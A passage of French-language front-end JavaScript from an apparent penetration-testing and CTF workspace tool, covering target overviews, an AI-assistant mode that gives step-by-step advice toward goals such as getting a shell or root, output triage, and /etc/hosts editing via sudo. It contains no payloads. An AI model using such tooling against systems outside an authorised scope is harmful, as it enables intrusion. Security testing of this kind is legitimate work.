    && (!q || `${i.name} ${i.target || ""} ${i.domain || ""} ${i.network || ""}`.toLowerCase().includes(q)));
  if (!items.length) return [h("p", { class: "muted" }, OV.data.items.length ? "Aucune cible ne correspond." : "Aucune cible pour l'instant : crée-en une avec « + Nouvelle cible ».")];
  const out = [];
  for (const m of ["ctf", "reel", "bounty"]) {
    const mine = items.filter((i) => i.mode === m);
    if (!mine.length) continue;
    const groups = {};
    mine.forEach((i) => (groups[i.network] = groups[i.network] || []).push(i));
    const order = Object.entries(groups).sort((a, b) => Math.max(...b[1].map((i) => i.last)) - Math.max(...a[1].map((i) => i.last)));
    out.push(h("section", { class: "ov-mode" }, h("h3", {}, `${MODE_BTN[m]} `, h("span", { class: "muted small" }, `${mine.length} cible(s)`)),
      ...order.map(([net, list]) => h("div", { class: "ov-net" },
        h("h4", {}, m === "bounty" ? "🌐 " : "🖧 ", net, h("span", { class: "muted small" }, ` · ${list.length}`)),
        h("div", { class: "ov-grid" }, list.sort((a, b) => b.last - a.last).map(ovCard))))));
  }
  const broken = items.filter((i) => i.error);
  if (broken.length) out.push(h("section", { class: "ov-mode" }, h("h3", {}, "⚠ Illisibles"), h("div", { class: "ov-grid" }, broken.map(ovCard))));
  return out;
}

function drawOverview() {
  const t = OV.data.totals;
  const tile = (n, label, cls = "") => h("div", { class: `tile ${cls}` }, h("b", {}, n), h("span", {}, label));
  const total = Math.max(1, t.targets);
  const bar = h("div", { class: "ov-stagebar", title: "Avancement de toutes tes cibles" },
    Object.entries(STAGE).filter(([s]) => t.by_stage[s]).map(([s, [label, cls]]) =>
      h("span", { class: cls, style: `flex:${t.by_stage[s]}` }, `${label} ${t.by_stage[s]}`)));
  const sections = h("div", {}, ...ovSections());
  const search = h("input", { placeholder: "Chercher une cible, une IP, un domaine…", value: OV.q,
    oninput: (e) => { OV.q = e.target.value; sections.replaceChildren(...ovSections()); } });
  const chip = (m, label, n) => h("button", { class: "chip" + (OV.mode === m ? " on" : ""), onclick: () => { OV.mode = m; drawOverview(); } },
    `${label}${n != null ? ` (${n})` : ""}`);
  $("#ov-body").replaceChildren(...[
    h("div", { class: "tiles" }, ...[tile(t.targets, "cibles"), tile(t.running, "jobs en cours"),
      tile(`${t.user_flags} / ${t.root_flags}`, "boxes user / root", t.root_flags ? "win" : ""),
      tile(t.high, "résultats critiques", t.high ? "hot" : ""),
      t.by_mode.bounty ? tile(t.pending, "rapports en attente") : null,
      t.by_mode.bounty ? tile(`${t.paid} €`, "primes reçues", t.paid ? "win" : "") : null].filter(Boolean)),
    t.targets ? bar : null,
    ...(OV.data.missions || []).map((m) => h("div", { class: "panel ov-chain" }, h("h3", {}, `🔗 ${m.mission} : chemin d'attaque`), chainMap(m))),
    h("div", { class: "ov-bar" }, chip("", "Tout", t.targets), chip("ctf", MODE_BTN.ctf, t.by_mode.ctf),
      chip("reel", MODE_BTN.reel, t.by_mode.reel), chip("bounty", MODE_BTN.bounty, t.by_mode.bounty), search),
    sections].filter(Boolean));
}

// ── Mode IA : l'IA de son choix, en plus du mode CTF / Réel / Bug bounty ─────
const AI = { cfg: null };
const aiOn = () => !!(S.state && S.state.ai_mode);
const aiWho = (cfg, model) => `${cfg.providers[cfg.provider]?.label || cfg.provider} (${model || cfg.model})`;

// Mode quête : affiché par défaut, coupé d'un clic pour faire la box sans aide (réglage par cible).
const questsOn = () => !!S.state && S.state.quests_on !== false && S.state.mode !== "bounty";

function renderQuestToggle() {
  const b = $("#quest-toggle");
  b.hidden = !S.state || S.state.mode === "bounty";      // pas de quêtes en bug bounty
  b.classList.toggle("on", questsOn());
  b.textContent = questsOn() ? "🗺️ Quêtes : activées" : "🗺️ Quêtes : coupées";
}

async function toggleQuests() {
  const on = S.state.quests_on === false;
  try {
    await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { quests_on: on } });
    toast(on ? "Mode quête activé" : "Mode quête coupé : à toi de jouer");
    await refreshState();
  } catch (e) { toast(e.message, true); }
}

function renderAiToggle() {
  const b = $("#ai-toggle");
  b.classList.toggle("on", aiOn());
  b.textContent = aiOn() ? "🤖 Mode IA : activé" : "🤖 Mode IA";
  $("#console-ai").hidden = $("#console-triage").hidden = !(aiOn() && S.job);
}

async function loadAiCfg() { AI.cfg = await api("/api/ai"); return AI.cfg; }

async function setAiMode(on) {
  try {
    await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { ai_mode: on } });
    toast(on ? `Mode IA activé (${aiWho(AI.cfg)}). Les boutons 🤖 apparaissent sur le tableau de bord, les résultats et la console.`
      : "Mode IA désactivé : plus rien n'est envoyé à l'IA pour cette cible.");
    await refreshState();
  } catch (e) { toast(e.message, true); }
}

async function toggleAi() {
  if (!S.ws) return toast("Choisis d'abord une cible", true);
  if (aiOn()) return setAiMode(false);
  const cfg = await loadAiCfg();
  if (!cfg.ready) return aiSettingsDialog(() => setAiMode(true));
  setAiMode(true);
}

function aiSettingsDialog(afterSave = null) {
  const cfg = AI.cfg;
  let provider = cfg.provider || "claude";
  const draw = () => {
    const p = cfg.providers[provider];
    const model = h("input", { name: "model", list: "ai-models", placeholder: p.default,
      value: provider === cfg.provider ? cfg.model : p.default });
    const key = h("input", { name: "key", type: "password", autocomplete: "off",
      placeholder: p.key_set ? `Clé enregistrée (${p.key_hint})${p.key_from_env ? ` lue dans ${p.env.join(" ou ")}` : ""} : laisse vide pour la garder`
        : provider === "local" ? "Facultative pour Ollama" : "Colle ta clé API" });
    const base = provider === "local" ? h("label", {}, "Adresse du serveur (format OpenAI)",
      h("input", { name: "base_url", value: cfg.base_url || "http://127.0.0.1:11434/v1" })) : null;
    const skip = h("input", { type: "checkbox", checked: cfg.skip_preview });
    const status = h("p", { class: "muted small" });
    const body = () => ({ provider, model: model.value.trim(), key: key.value.trim() || null,
      base_url: base ? base.querySelector("input").value.trim() : "", skip_preview: skip.checked });
    const save = async () => {
      AI.cfg = await api("/api/ai", { method: "PUT", body: body() });
      Object.assign(cfg, AI.cfg); key.value = "";
      return AI.cfg;
    };
    $("#ai-title").textContent = "Réglages du mode IA";
    $("#ai-body").replaceChildren(...[
      h("p", { class: "muted small" }, "Choisis l'IA qui analyse tes résultats. La clé reste sur ta machine (~/.chocoscan/ai.json, lisible par toi seul) et l'interface ne la réaffiche jamais."),
      h("div", { class: "ai-providers" }, Object.entries(cfg.providers).map(([id, x]) =>
        h("button", { class: "ai-prov" + (id === provider ? " active" : ""), onclick: () => { provider = id; draw(); } },
          h("strong", {}, x.label), h("span", { class: "muted small" }, x.key_set ? `clé ${x.key_hint}` : id === "local" ? "rien ne sort de ta machine" : "pas de clé"),
          id === cfg.provider ? h("span", { class: "ai-check" }, "✓") : null))),
      p.install ? h("div", { class: "hint small", id: "ai-install" }, `${p.label} a besoin d'un paquet en plus. Lance cette commande dans ton terminal, puis « Tester la connexion » :`,
        h("div", { class: "row left" }, h("code", {}, p.install), h("button", { class: "ghost small", onclick: () => copy(p.install) }, "Copier"))) : null,
      h("label", {}, "Modèle", model, h("datalist", { id: "ai-models" }, p.models.map((m) => h("option", { value: m })))),
      base,
      h("label", {}, "Clé API", key),
      p.key_url ? h("p", { class: "muted small" }, "Obtenir une clé : ", h("a", { href: p.key_url, target: "_blank", rel: "noreferrer" }, p.key_url),
        provider === "claude" ? " (ou connecte-toi une fois avec « ant auth login »)" : "") : null,
      h("label", { class: "chk opt" }, skip, "Envoyer directement, sans montrer d'abord ce qui part"),
      h("p", { class: "hint small" }, "⚠ Bug bounty : certains programmes interdisent de partager leurs données avec un tiers. Les secrets sont masqués avant l'envoi, mais les URLs et les résultats partent. Le modèle local (Ollama) n'envoie rien dehors."),
      h("div", { class: "row left" },
        h("button", { onclick: async () => {
          try {
            const { install } = (await save()).providers[provider];
            if (afterSave && install) return toast("Réglages enregistrés. Il reste le paquet à installer pour activer le mode IA", true);
            toast("Réglages enregistrés"); $("#dlg-ai").close(); if (afterSave && AI.cfg.ready) afterSave(); else if (aiOn()) render(); }
          catch (e) { toast(e.message, true); } } }, afterSave ? "Enregistrer et activer" : "Enregistrer"),
        h("button", { class: "ghost", onclick: async () => {
          status.textContent = "Test en cours…";
          try { await save(); const r = await api("/api/ai/test", { method: "POST" }); status.textContent = `✓ ${aiWho(AI.cfg, r.model)} répond : ${r.text}`; }
          catch (e) { status.textContent = "✗ " + e.message; } } }, "Tester la connexion"),
        p.key_set && !p.key_from_env ? h("button", { class: "ghost danger", onclick: async () => {
          try { AI.cfg = await api("/api/ai", { method: "PUT", body: { provider, model: model.value.trim(), clear_key: true } }); Object.assign(cfg, AI.cfg); draw(); toast("Clé supprimée"); }
          catch (e) { toast(e.message, true); } } }, "Supprimer la clé") : null),
      status,
    ].filter(Boolean));
  };
  draw();
  if (!$("#dlg-ai").open) $("#dlg-ai").showModal();
}

// Rendu Markdown minimal, construit nœud par nœud (jamais d'innerHTML avec la réponse de l'IA)
function inlineMd(line) {
  return line.split(/(`[^`]+`|\*\*[^*]+\*\*)/g).filter(Boolean).map((part) =>
    part.startsWith("`") && part.endsWith("`") && part.length > 2 ? h("code", {}, part.slice(1, -1))
      : part.startsWith("**") && part.endsWith("**") && part.length > 4 ? h("strong", {}, ...inlineMd(part.slice(2, -2))) : part);
}
function mdView(text) {
  const out = [];
  text.split(/^```[^\n]*\n?/m).forEach((chunk, i) => {
    if (i % 2) { out.push(h("pre", { class: "xpl-code" }, chunk.replace(/\n$/, ""))); return; }
    for (const line of chunk.split("\n")) {
      const m = line.match(/^(#{1,6})\s+(.*)/);
      const it = line.trim().match(/^[_*]([^_*].*[^_*])[_*]$/);     // ligne entière en italique : _remarque_
      if (m) out.push(h("h4", {}, ...inlineMd(m[2])));
      else if (it) out.push(h("p", {}, h("em", {}, ...inlineMd(it[1]))));
      else if (line.trim() && !it) out.push(h("p", { class: /^\s*([-*]|\d+[.)])\s|^\s{2,}\S/.test(line) ? "li" : "" }, ...inlineMd(line.trim())));
    }
  });
  return h("div", { class: "ai-text" }, out);
}

async function pinAiNote(n) {
  try {
    await api(`/api/workspaces/${S.ws}/journal`, { method: "POST", body: { kind: "note", text: `🤖 ${n.title}`.slice(0, 500), detail: n.text } });
    toast("Ajouté au journal de bord");
  } catch (e) { toast(e.message, true); }
}

function aiNoteActions(n) {
  return h("div", { class: "row left" },
    h("button", { class: "ghost small", onclick: () => copy(n.text) }, "Copier"),
    h("button", { class: "ghost small", title: "Garder cette réponse dans le journal de bord (et donc le writeup)", onclick: () => pinAiNote(n) }, "📌 Journal"),
    n.kind === "report" ? h("button", { class: "ghost small", onclick: () =>
      triggerBlobDownload(new Blob([n.text], { type: "text/markdown" }), "rapport-ia.md") }, "Télécharger (.md)") : null);
}

function showAiNote(n) {
  $("#ai-title").textContent = `🤖 ${n.title}`;
  $("#ai-body").replaceChildren(...[
    h("p", { class: "muted small" }, `${AI.cfg?.providers?.[n.provider]?.label || n.provider} (${n.model}) · ${fmtDate(n.ts)}`,
      n.masked ? ` · ${n.masked} secret(s) masqué(s) avant l'envoi` : "", n.note ? ` · ${n.note}` : ""),
    h("p", { class: "hint small" }, "L'IA se trompe parfois : vérifie à la main avant d'agir, et surtout avant d'envoyer un rapport."),
    mdView(n.text), aiNoteActions(n)].filter(Boolean));
  if (!$("#dlg-ai").open) $("#dlg-ai").showModal();
}

// Demande à l'IA : on montre d'abord ce qui part (secrets masqués), puis on envoie
async function aiAsk(body) {
  try {
    const cfg = AI.cfg || await loadAiCfg();
    if (!cfg.ready) return aiSettingsDialog(() => aiAsk(body));
    // L'aperçu part sans l'image (lourde) : elle n'est jointe qu'au vrai envoi
    const { image, media_type, ...meta } = body;
    const pre = await api(`/api/workspaces/${S.ws}/ai`, { method: "POST", body: { ...meta, send: false } });
    const send = async () => {
      const ws = S.ws;
      $("#ai-title").textContent = `🤖 ${pre.title}`;
      $("#ai-body").replaceChildren(h("p", { class: "ai-wait" }, `${aiWho(cfg, pre.model)} réfléchit… (de quelques secondes à quelques minutes)`));
      if (!$("#dlg-ai").open) $("#dlg-ai").showModal();
      try {
        const note = await api(`/api/workspaces/${ws}/ai`, { method: "POST", body: { ...body, send: true } });
        if (S.ws !== ws || !S.state) return;
        S.state.ai_notes = [note, ...(S.state.ai_notes || [])].slice(0, 30);
        showAiNote(note);
        if (body.kind === "step") await refreshState();
        else if (S.phase === "dashboard") scheduleDash();
      } catch (e) {
        $("#ai-body").replaceChildren(h("p", { class: "error" }, e.message),
          h("div", { class: "row left" }, h("button", { class: "small", onclick: send }, "Réessayer"),
            h("button", { class: "ghost small", onclick: () => aiSettingsDialog() }, "⚙ Réglages")));
      }
    };
    if (cfg.skip_preview && !image) return send();      // une image n'est jamais masquée : aperçu toujours montré
    $("#ai-title").textContent = `🤖 ${pre.title}`;
    $("#ai-body").replaceChildren(...[
      h("p", {}, `Envoyer à ${aiWho(cfg, pre.model)} : ${pre.chars.toLocaleString("fr-FR")} caractères`,
        pre.masked ? `, ${pre.masked} secret(s) masqué(s)` : "", image ? " et cette capture" : "", "."),
      image ? h("img", { class: "ai-thumb", src: `data:${media_type};base64,${image}`, alt: "Capture envoyée" }) : null,
      image ? h("p", { class: "hint small" }, "⚠ La capture part telle quelle : ChocoScan ne peut pas y masquer les secrets. "
        + "Floute avant tout cookie, jeton ou mot de passe visible.") : null,
      S.state.mode === "bounty" && cfg.provider !== "local" ? h("p", { class: "hint small" },
        "⚠ Bug bounty : vérifie que les règles du programme autorisent l'envoi de ces données à un service tiers.") : null,
      h("details", {}, h("summary", {}, "Voir exactement ce qui sera envoyé"), h("pre", { class: "xpl-code report-md" }, pre.prompt)),
      h("div", { class: "row left" }, h("button", { onclick: send }, "Envoyer"),
        h("button", { class: "ghost", onclick: () => $("#dlg-ai").close() }, "Annuler"),
        h("button", { class: "ghost", onclick: () => aiSettingsDialog() }, "⚙ Réglages")),
    ].filter(Boolean));
    if (!$("#dlg-ai").open) $("#dlg-ai").showModal();
  } catch (e) { toast(e.message, true); }
}

const AI_GOALS = {
  ctf: ["obtenir un shell", "trouver user.txt", "passer root et lire root.txt", "compromettre le domaine Active Directory"],
  reel: ["obtenir un premier accès", "élever ses privilèges", "trouver des identifiants réutilisables"],
  bounty: ["trouver un IDOR ou un contrôle d'accès cassé", "trouver une prise de contrôle de sous-domaine", "trouver une fuite de données sensibles"],
};

async function setObjective(text) {
  try {
    await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { ai_objective: text } });
    toast(text ? `Objectif : ${text}` : "Objectif retiré"); await refreshState();
  } catch (e) { toast(e.message, true); }
}

// Réduit la capture (côté navigateur) : moins de jetons, envoi plus rapide, texte toujours lisible
const IMG_MAX = 1568;
function shrinkImage(file) {
  return new Promise((resolve, reject) => {
    const url = URL.createObjectURL(file);
    const img = new Image();
    img.onload = () => {
      const k = Math.min(1, IMG_MAX / Math.max(img.width, img.height));
      const c = document.createElement("canvas");
      c.width = Math.round(img.width * k); c.height = Math.round(img.height * k);
      c.getContext("2d").drawImage(img, 0, 0, c.width, c.height);
      URL.revokeObjectURL(url);
      let type = "image/png", data = c.toDataURL(type);
      if (data.length > 4 * 1024 * 1024) { type = "image/jpeg"; data = c.toDataURL(type, 0.85); }   // PNG trop lourd
      resolve({ media_type: type, image: data.split(",")[1] });
    };
    img.onerror = () => { URL.revokeObjectURL(url); reject(new Error("Image illisible")); };
    img.src = url;
  });
}

function imageDialog() {
  let picked = null;
  const thumb = h("div", { class: "ai-drop muted small" }, "Choisis ou colle (Ctrl+V) une capture : page web, formulaire, erreur, config…");
  const q = h("input", { maxlength: 2000, placeholder: "Question (facultatif) : ex. quels tests sur ce formulaire ?" });
  const take = async (file) => {
    if (!file || !file.type.startsWith("image/")) return toast("Choisis une image", true);
    try {
      picked = await shrinkImage(file);
      thumb.replaceChildren(h("img", { class: "ai-thumb", src: `data:${picked.media_type};base64,${picked.image}`, alt: "Capture" }));
    } catch (e) { toast(e.message, true); }
  };
  const input = h("input", { type: "file", accept: "image/png,image/jpeg,image/webp,image/gif", onchange: (e) => take(e.target.files[0]) });
  const dlg = $("#dlg-ai");
  dlg.onpaste = (e) => { const f = [...(e.clipboardData?.files || [])].find((x) => x.type.startsWith("image/")); if (f) take(f); };
  dlg.addEventListener("close", () => { dlg.onpaste = null; }, { once: true });
  $("#ai-title").textContent = "🖼 Analyser une capture";
  $("#ai-body").replaceChildren(
    h("p", { class: "muted small" }, "L'IA décrit ce que la capture révèle pour la sécurité et propose les tests à tenter. Marche avec Claude, Gemini et les modèles locaux qui voient les images (llava, llama3.2-vision…)."),
    input, thumb, q,
    h("p", { class: "hint small" }, "⚠ La capture part telle quelle, sans masquage : floute d'abord tout secret visible."),
    h("div", { class: "row left" }, h("button", { onclick: () => {
      if (!picked) return toast("Choisis d'abord une capture", true);
      dlg.onpaste = null;
      aiAsk({ kind: "image", question: q.value.trim(), ...picked });
    } }, "Analyser")));
  if (!dlg.open) dlg.showModal();
}

function triageDialog() {
  const ta = h("textarea", { rows: 14, class: "mono", placeholder: "Colle ici la sortie de linpeas, winPEAS, pspy, sudo -l, getcap, enum4linux…" });
  $("#ai-title").textContent = "🔎 Trier une sortie";
  $("#ai-body").replaceChildren(
    h("p", { class: "muted small" }, "L'IA classe les pistes de la plus prometteuse à la moins prometteuse, avec la ligne qui la montre et la commande pour la vérifier. Les mots de passe et jetons sont masqués avant l'envoi. Pour un job lancé dans ChocoScan, utilise plutôt « 🔎 Pistes » dans la console."),
    ta,
    h("div", { class: "row left" }, h("button", { onclick: () => { if (ta.value.trim()) aiAsk({ kind: "triage", text: ta.value }); else toast("Colle d'abord une sortie", true); } }, "Trier les pistes")));
  if (!$("#dlg-ai").open) $("#dlg-ai").showModal();
}

function guidedBlock() {
  const st = S.state, steps = st.ai_steps || [];
  const last = steps[steps.length - 1];
  const head = h("div", { class: "ai-head" },
    h("h4", {}, "🧭 Pas à pas guidé", steps.length ? h("span", { class: "muted small" }, ` · ${steps.length} étape(s)`) : null),
    steps.length ? h("button", { class: "ghost small", title: "Effacer les étapes et repartir de zéro", onclick: async () => {
      await api(`/api/workspaces/${S.ws}/ai/steps`, { method: "DELETE" }); await refreshState(); } }, "Recommencer") : null);
  if (!last)
    return h("div", { class: "ai-guided" }, head,
      h("p", { class: "muted small" }, st.ai_objective
        ? `L'IA te donne une étape à la fois vers « ${st.ai_objective} ». Tu la lances toi-même, tu notes ce que ça a donné, et elle propose la suivante en lisant le dernier job.`
        : "Fixe d'abord un objectif juste au-dessus (ex : obtenir un shell), puis l'IA te guide une étape à la fois. Tu lances chaque étape toi-même."),
      h("button", { class: "small", disabled: !st.ai_objective, onclick: () => aiAsk({ kind: "step" }) }, "▶ Commencer"));
  const outcome = h("textarea", { rows: 3, maxlength: 5000,
    placeholder: "Ce que ça a donné : sortie utile, erreur, ce que tu as vu… (le dernier job lancé est lu tout seul)" });
  outcome.value = last.outcome || "";
  const older = steps.slice(0, -1).reverse();
  return h("div", { class: "ai-guided" }, ...[head,
    h("div", { class: "ai-step" }, mdView(last.text)),
    h("label", {}, "Résultat de cette étape", outcome),
    h("div", { class: "row left" },
      h("button", { class: "small", onclick: () => aiAsk({ kind: "step", outcome: outcome.value }) }, "Étape suivante ▶"),
      h("button", { class: "ghost small", title: "Garder ce résultat sans demander la suite", onclick: async () => {
        try { await api(`/api/workspaces/${S.ws}/ai/steps/last`, { method: "PATCH", body: { outcome: outcome.value } }); toast("Résultat noté"); await refreshState(); }
        catch (e) { toast(e.message, true); } } }, "Noter seulement"),
      h("button", { class: "ghost small", title: "Ajouter cette étape et son résultat au journal de bord", onclick: () =>
        pinAiNote({ title: `Étape ${last.n}`, text: last.text + (outcome.value.trim() ? `\n\nRésultat : ${outcome.value.trim()}` : "") }) }, "📌 Journal")),
    older.length ? h("details", { class: "ai-older" }, h("summary", {}, `Étapes précédentes (${older.length})`),
      older.map((x) => h("div", { class: "ai-old-step" },
        h("strong", {}, (x.text.split("\n").find((l) => l.trim()) || "").replace(/^#+\s*/, "")),
        h("p", { class: "muted small" }, x.outcome ? `Résultat : ${x.outcome}` : "Résultat non noté")))) : null,
  ].filter(Boolean));
}

function objectiveRow() {
  const cur = S.state.ai_objective || "";
  const inp = h("input", { list: "ai-goals", value: cur, maxlength: 300, placeholder: "Objectif (ex : obtenir un shell, passer root…)" });
  inp.onkeydown = (e) => { if (e.key === "Enter") setObjective(inp.value.trim()); };
  return h("div", { class: "ai-ask ai-goal" }, h("span", { class: "muted small" }, "🎯 Objectif"), inp,
    h("datalist", { id: "ai-goals" }, (AI_GOALS[S.state.mode] || AI_GOALS.ctf).map((g) => h("option", { value: g }))),
    h("button", { class: "ghost small", title: "Changer d'objectif efface les étapes du pas à pas", onclick: () => setObjective(inp.value.trim()) }, cur ? "Changer" : "Fixer"));
}

function aiPanel() {
  const q = h("input", { placeholder: "Pose une question sur cette cible (ex : comment exploiter ce service ?)", maxlength: 2000 });
  const ask = () => { if (q.value.trim()) aiAsk({ kind: "question", question: q.value.trim() }); };
  q.onkeydown = (e) => { if (e.key === "Enter") ask(); };
  const notes = (S.state.ai_notes || []).slice(0, 6);
  return h("div", { class: "panel ai-panel" }, ...[
    h("div", { class: "ai-head" }, h("h3", {}, "🤖 Assistant IA"),
      h("span", { class: "row left" },
        h("button", { class: "small", onclick: () => aiAsk({ kind: "next" }) }, "Que faire ensuite ?"),
        h("button", { class: "ghost small", onclick: async () => { await loadAiCfg(); aiSettingsDialog(); } }, "⚙ Réglages"))),
    objectiveRow(),
    guidedBlock(),
    h("div", { class: "ai-ask" }, q, h("button", { class: "ghost small", onclick: ask }, "Demander"),
      h("button", { class: "ghost small", title: "Coller une sortie (linpeas, pspy, sudo -l…) et classer les pistes", onclick: triageDialog }, "🔎 Trier une sortie"),
      h("button", { class: "ghost small", title: "Envoyer une capture d'écran (page, erreur, config) et demander les tests à tenter", onclick: imageDialog }, "🖼 Analyser une capture")),
    h("p", { class: "muted small" }, "Aussi : 🤖 Analyser sur chaque résultat, 🤖 Expliquer et 🔎 Pistes dans la console, 🤖 Améliorer sur un brouillon de rapport. Rien ne part sans ton clic, et les secrets sont masqués."),
    notes.length ? h("div", { class: "ai-notes" }, notes.map((n) => h("div", { class: "ai-note" },
      h("a", { href: "#", onclick: (e) => { e.preventDefault(); showAiNote(n); } }, n.title),
      h("span", { class: "muted small" }, ` ${fmtDate(n.ts)} · ${n.model}`),
      h("button", { class: "ghost small", title: "Supprimer", onclick: async () => {
        await api(`/api/workspaces/${S.ws}/ai/notes/${n.id}`, { method: "DELETE" }); await refreshState(); } }, "✕")))) : null,
  ].filter(Boolean));
}

// ── Noms d'hôte trouvés et /etc/hosts ─────────────────────────────────────────
const HOST_STATUS = { ok: ["✓ dans le fichier", "ok"], manquant: ["manquant", "warn"], "autre-ip": ["autre IP", "bad"] };

async function setDomain(dom) {
  await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { domain: dom } });
  toast(`Domaine ${dom} utilisé : ajouté au scope, URLs web mises à jour`);
  await refreshState();
}

// Écrit /etc/hosts ; si sudo veut un mot de passe, le demande dans la fenêtre (jamais gardé)
async function applyHosts(box, password) {
  const r = await api(`/api/workspaces/${S.ws}/hosts/apply`, { method: "POST", body: password === undefined ? {} : { password } });
  if (!r.need_password) {
    toast(r.added.length ? `Ajouté : ${r.added.join(", ")}` : "Rien à ajouter");
    await refreshState(); await hostsDialog();
    return;
  }
  const input = h("input", { type: "password", id: "hosts-password", autocomplete: "off", placeholder: "Mot de passe sudo" });
  box.replaceChildren(h("form", { class: "hosts-sudo", onsubmit: async (e) => {
    e.preventDefault();
    const pw = input.value; input.value = "";
    if (!pw) return;
    try { await applyHosts(box, pw); } catch (err) { toast(err.message, true); } } },
  h("label", { class: "small", for: "hosts-password" }, `${r.message}. Il sert une seule fois et n'est pas enregistré.`),
  h("div", { class: "hosts-cmd" }, input, h("button", { class: "small" }, "Valider"))));
  input.focus();
}

async function hostsDialog() {
  const dlg = $("#dlg-hosts"), body = $("#hosts-body");
  const ws = S.ws;
  let r;
  try { r = await api(`/api/workspaces/${ws}/hosts`); } catch (e) { toast(e.message, true); return; }
  if (S.ws !== ws || !S.state) return;
  const st = S.state;
  const use = (name) => h("button", { class: "small", onclick: async () => {
    try { await setDomain(name); await hostsDialog(); } catch (e) { toast(e.message, true); } } }, "Utiliser ce domaine");
  const best = r.names.find((n) => n.name === r.domain);
  body.replaceChildren(...[
    h("h3", {}, "Noms d'hôte trouvés"),
    !r.names.length ? h("p", { class: "muted" },
      "Rien pour l'instant. Lance un scan nmap : ChocoScan repère les redirections web (box.htb), le domaine AD (LDAP, NTLM, SMB), les certificats TLS et les vhosts trouvés par ffuf.") : null,
    r.domain && r.domain !== st.domain ? h("div", { class: "hosts-best" },
      h("div", { class: "grow" }, h("strong", {}, `Domaine conseillé : ${r.domain}`),
        h("div", { class: "muted small" }, `trouvé par ${best ? best.source : "?"}` + (st.domain ? ` · domaine actuel : ${st.domain}` : ""))),
      use(r.domain)) : null,
    r.names.length ? h("table", { class: "hosts-table" },
      h("tr", {}, h("th", {}, "Nom"), h("th", {}, "IP"), h("th", {}, "Trouvé par"), h("th", {}, r.path), h("th", {}, "")),
      ...r.names.map((n) => h("tr", {},
        h("td", { class: "mono" }, n.name + (n.name === st.domain ? "  (domaine)" : "")),
        h("td", { class: "mono" }, n.ip),
        h("td", { class: "muted small" }, n.source),
        h("td", {}, h("span", { class: `hstat ${HOST_STATUS[n.status][1]}` }, HOST_STATUS[n.status][0])),
        h("td", {}, n.kind === "domain" && n.name !== st.domain && n.name !== r.domain ? use(n.name) : null)))) : null,
    r.scope_missing && r.scope_missing.length ? h("div", { class: "hosts-best" },
      h("div", { class: "grow" }, h("strong", {}, `Hors scope : ${r.scope_missing.join(", ")}`),
        h("div", { class: "muted small" }, "Trouvés sur une IP du scope. Sans eux, le repeater et les outils refusent ces noms (en-tête Host compris).")),
      h("button", { class: "small", onclick: async () => {
        try {
          const x = await api(`/api/workspaces/${S.ws}/hosts/scope`, { method: "POST", body: {} });
          toast(`Ajouté au scope : ${x.added.join(", ")}`); await hostsDialog(); await refreshState();
        } catch (e) { toast(e.message, true); } } }, "Ajouter au scope")) : null,
    ...r.stale.map((x) => h("p", { class: "error small" }, x)),
    ...r.protected.map((x) => h("p", { class: "muted small" }, `${x} est aussi le nom de ta machine : à changer à la main si besoin (${r.path}).`)),
    r.fixable ? h("div", { id: "hosts-apply" },
      h("button", { onclick: async (e) => {
        const btn = e.currentTarget; btn.disabled = true;
        try { await applyHosts(btn.parentElement); } catch (err) { toast(err.message, true); btn.disabled = false; } } },
      `Ajouter ${r.fixable} nom(s) à ${r.path}`),
      h("div", { class: "muted small" }, "Une ancienne IP est remplacée, le reste du fichier ne change pas.")) : null,
    r.missing ? h("details", {}, h("summary", { class: "small" }, `Le faire à la main (${r.admin})`),
      r.stale.length ? h("p", { class: "small" }, `Supprime d'abord les anciennes lignes de ${r.path}.`) : null,
      h("div", { class: "hosts-cmd" }, h("pre", { class: "mono grow" }, r.command),
        h("button", { class: "small", onclick: () => copy(r.command) }, "Copier"))) : null,
    r.names.length && !r.missing ? h("p", { class: "small" }, `✓ Tous les noms sont dans ${r.path}.`) : null,
    r.names.length ? h("div", { class: "row left" }, h("button", { class: "ghost", onclick: async () => {
      await hostsDialog(); await refreshState(); } }, "J'ai ajouté, revérifier")) : null,
  ].filter(Boolean));
  if (!dlg.open) dlg.showModal();
}

const MODE_LABEL = { ctf: "CTF", reel: "Réel", bounty: "Bug bounty" };
const MODE_BTN = { ctf: "⚡ CTF", reel: "🛡 Réel", bounty: "🐞 Bug bounty" };
const QUIET = new Set(["reel", "bounty"]);
const MODE_HELP = {
  ctf: "CTF : rapide et agressif (nmap -T4, ffuf 50 threads…)",
  reel: "Réel : lent et discret (nmap -T3 --max-rate 100, ffuf -rate 20…). Les outils bruyants demandent confirmation et les playbooks les sautent.",
  bounty: "Bug bounty : aussi lent que le mode réel, exclusions de scope respectées et en-tête du programme ajouté aux requêtes web. Lis toujours les règles du programme.",
};

function renderModeSwitch() {
  const cur = S.state.mode || "ctf";
  $("#mode-switch").replaceChildren(...Object.keys(MODE_LABEL).map((m) =>
    h("button", { class: `seg-btn${m === cur ? " active " + m : ""}`, title: MODE_HELP[m], onclick: () => setMode(m) },
      MODE_BTN[m])));
}

async function setMode(mode) {
  if (mode === S.state.mode) return;
  try {
    await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { mode } });
    toast(MODE_HELP[mode]); await refreshState();
  } catch (e) { toast(e.message, true); }
}

async function refreshJobs() {
  const ws = S.ws;
  const list = await api(`/api/workspaces/${ws}/jobs`);
  if (S.ws !== ws) return;
  // La fin d'un job a pu arriver en direct pendant la requête : elle ne revient pas en arrière
  const ended = new Map(S.jobs.filter((j) => j.status !== "running").map((j) => [j.id, j]));
  S.jobs = list.map((j) => (j.status === "running" && ended.get(j.id)) || j);
  renderJobs();
  if (S.jobs.some((j) => SHELL_TOOLS.has(j.tool))) await refreshShells();
}

function newWorkspaceDialog(prefill) {
  const dlg = $("#dlg-ws"); $("#form-ws").reset();
  if (prefill && !(prefill instanceof Event))
    for (const [k, v] of Object.entries(prefill)) { const el = $("#form-ws").elements[k]; if (el) el.value = v; }
  dlg.returnValue = "";
  dlg.showModal();
  dlg.onclose = async () => {
    if (dlg.returnValue !== "ok") return;
    const f = new FormData($("#form-ws"));
    try {
      await api("/api/workspaces", { method: "POST", body: {
        name: f.get("name"), target: f.get("target"), domain: f.get("domain"), mode: f.get("mode"),
        scope: f.get("scope").split(",").map((s) => s.trim()).filter(Boolean),
        exclude: f.get("exclude").split(",").map((s) => s.trim()).filter(Boolean), header: f.get("header").trim(),
        mission: f.get("mission").trim(), via: f.get("via").trim(),
      }});
